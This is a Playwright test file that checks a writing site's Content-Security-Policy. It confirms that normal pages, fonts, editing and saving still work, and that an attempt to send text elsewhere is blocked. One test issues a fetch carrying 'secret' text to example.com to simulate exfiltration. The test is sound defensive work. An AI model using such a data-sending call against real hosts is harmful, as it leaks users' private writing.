// The security policy sent by the host: it must stop nothing the site needs, and stop writing from leaving.
import { expect, type Page, test } from '@playwright/test'
import { body, newDocument, openSample, saved } from './helpers.ts'

const watch = async (page: Page) => {
  const stopped: string[] = []
  await page.exposeFunction('stopped', (s: string) => { stopped.push(s) })
  await page.addInitScript(() => addEventListener('securitypolicyviolation', (e) => (window as unknown as { stopped(s: string): void }).stopped(`${location.pathname}: ${e.effectiveDirective} ${e.blockedURI}`)))
  return stopped
}

test('nothing the site needs is stopped', async ({ page }) => {
  const stopped = await watch(page)
  for (const path of ['/', '/docs', '/docs/algorithms', '/docs/benchmarks', '/under-the-hood', '/nowhere']) {
    const response = await page.goto(path)
    expect(response!.headers()['content-security-policy'], path).toContain("connect-src 'self'")
    await page.evaluate(() => document.fonts.ready)
    expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily), path).toContain('Overpass')
  }
  await page.goto('/')
  await page.getByRole('region', { name: 'Live editor' }).scrollIntoViewIfNeeded()
  await expect(body(page)).toContainText('So I looked.')
  await openSample(page)
  await page.getByRole('button', { name: 'Word ages' }).click()
  await page.getByRole('button', { name: 'Compare', exact: true }).click()
  await expect(page.getByRole('region', { name: 'Comparison' })).toBeVisible()
  await newDocument(page, 'kept here')
  await page.reload()
  await saved(page)
  await expect(body(page)).toContainText('kept here')
  expect(stopped).toEqual([])
})

test('the browser stops a page that tries to send writing elsewhere', async ({ page }) => {
  const stopped = await watch(page)
  await newDocument(page, 'secret')
  const sent = await page.evaluate(() => fetch('https://example.com/?text=secret').then(() => 'sent', () => 'stopped'))
  expect(sent).toBe('stopped')
  await expect.poll(() => stopped.join()).toContain('connect-src')
})
